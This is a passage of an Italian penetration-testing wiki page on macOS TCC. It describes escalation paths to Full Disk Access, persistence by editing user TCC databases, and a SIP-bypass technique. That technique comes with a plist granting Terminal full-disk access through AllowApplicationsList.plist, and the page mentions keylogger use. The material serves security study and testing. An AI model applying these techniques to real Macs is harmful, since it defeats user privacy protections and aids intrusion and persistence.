### <span class="translation-source-anchor" id="ktccserviceaccessibility-to-fda"></span>`kTCCServiceAccessibility` a FDA\*

Consulta questa pagina per alcuni [**payload per abusare dei permessi di Accessibilità**](macos-tcc-payloads.md#accessibility) per ottenere un'escalation dei privilegi fino a FDA\* o, per esempio, eseguire un keylogger.

### <span class="translation-source-anchor" id="endpoint-security-client-to-fda"></span>**Da Endpoint Security Client a FDA**

Se hai **`kTCCServiceEndpointSecurityClient`**, hai FDA. Fine.

### <span class="translation-source-anchor" id="system-policy-sysadmin-file-to-fda"></span>Da System Policy SysAdmin File a FDA

**`kTCCServiceSystemPolicySysAdminFiles`** consente di **modificare** l'attributo **`NFSHomeDirectory`** di un utente, cambiandone la cartella home e consentendo quindi di **bypassare TCC**.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="user-tcc-db-to-fda"></span>Dal database TCC dell'utente a FDA

Se ottieni i **permessi di scrittura** sul database **TCC dell'utente**, **non puoi** concederti i permessi **`FDA`**: può farlo solo il database di sistema.

Ma **puoi** concederti **`Automation rights to Finder`** e abusare della tecnica precedente per ottenere un'escalation dei privilegi fino a FDA\*.

### <span class="translation-source-anchor" id="fda-to-tcc-permissions"></span>**Da FDA ai permessi TCC**

Il nome di **Full Disk Access** in TCC è **`kTCCServiceSystemPolicyAllFiles`**

Non credo che questa sia una vera escalation dei privilegi, ma nel caso ti sia utile: se controlli un programma con FDA, puoi **modificare il database TCC degli utenti e concederti qualsiasi accesso**. Può essere utile come tecnica di persistenza nel caso in cui tu perda i permessi FDA.

### <span class="translation-source-anchor" id="sip-bypass-to-tcc-bypass"></span>**Dal bypass di SIP al bypass di TCC**

Il **database TCC** di sistema è protetto da **SIP**; per questo solo i processi con gli **entitlement indicati potranno modificarlo**. Pertanto, se un attaccante trova un **bypass di SIP** per un **file** (ossia riesce a modificare un file soggetto alle restrizioni di SIP), potrà:

- **Rimuovere la protezione** di un database TCC e concedersi tutti i permessi TCC. Potrebbe, per esempio, sfruttare uno qualsiasi di questi file:
  - Il database TCC di sistema
  - REG.db
  - MDMOverrides.plist

Tuttavia, esiste un'altra possibilità per sfruttare questo **bypass di SIP per bypassare TCC**: il file `/Library/Apple/Library/Bundles/TCC_Compatibility.bundle/Contents/Resources/AllowApplicationsList.plist` è una lista di applicazioni consentite che richiedono un'eccezione TCC. Pertanto, se un attaccante riesce a **rimuovere la protezione SIP** da questo file e ad aggiungere la **propria applicazione**, l'applicazione potrà bypassare TCC.\
Per esempio, per aggiungere Terminal:

```bash
# Get needed info
codesign -d -r- /System/Applications/Utilities/Terminal.app
```

AllowApplicationsList.plist:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
	<key>Services</key>
	<dict>
		<key>SystemPolicyAllFiles</key>
		<array>
			<dict>
				<key>CodeRequirement</key>
				<string>identifier &quot;com.apple.Terminal&quot; and anchor apple</string>
				<key>IdentifierType</key>
				<string>bundleID</string>
				<key>Identifier</key>
				<string>com.apple.Terminal</string>
			</dict>
		</array>
	</dict>
</dict>
</plist>
```

### <span class="translation-source-anchor" id="tcc-bypasses"></span>Bypass di TCC


{{#ref}}
macos-tcc-bypasses/
{{#endref}}



## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Un'analisi approfondita di TCC.db di macOS - Blog di Rainforest QA](https://www.rainforestqa.com/blog/macos-tcc-db-deep-dive)
- [2] [maclTrack.command - script per monitorare com.apple.macl (Gist di brunerd)](https://gist.githubusercontent.com/brunerd/8bbf9ba66b2a7787e1a6658816f3ad3b/raw/34cabe2751fb487dc7c3de544d1eb4be04701ac5/maclTrack.command)
- [3] [Monitorare e gestire com.apple.macl](https://www.brunerd.com/blog/2020/01/07/track-and-tackle-com-apple-macl/)
- [4] [Aggirare le protezioni della privacy degli utenti di macOS TCC per errore e intenzionalmente](https://www.sentinelone.com/labs/bypassing-macos-tcc-user-privacy-protections-by-accident-and-design/)
- [5] [Cambiare la directory home e aggirare TCC, ovvero CVE-2020-27937](https://wojciechregula.blog/post/change-home-directory-and-bypass-tcc-aka-cve-2020-27937/)
- [6] [SQL injection in TCC: e perché (probabilmente) non era un rischio per la sicurezza (questa volta)](https://wts.dev/posts/tcc-sql-injection/)
- [7] [Posizione e acquisizione di TCC.db su macOS](https://www.tccparser.com/en/blog/tcc-db-location-acquisition)
- [8] [Configurazione della sandbox delle app di macOS](https://developer.apple.com/documentation/xcode/configuring-the-macos-app-sandbox)
- [9] [Entitlement per la fotocamera](https://developer.apple.com/documentation/bundleresources/entitlements/com.apple.security.device.camera)
- [10] [Impostazioni del payload di gestione dei dispositivi per il controllo delle preferenze sulla privacy dei dispositivi Apple](https://support.apple.com/guide/deployment/privacy-preferences-policy-control-payload-dep38df53c2a/web)
- [11] [Analisi di un'intrusione in macOS dall'esca alla compromissione](https://www.microsoft.com/en-us/security/blog/2026/04/16/dissecting-sapphire-sleets-macos-intrusion-from-lure-to-compromise/)

{{#include ../../../../banners/hacktricks-training.md}}
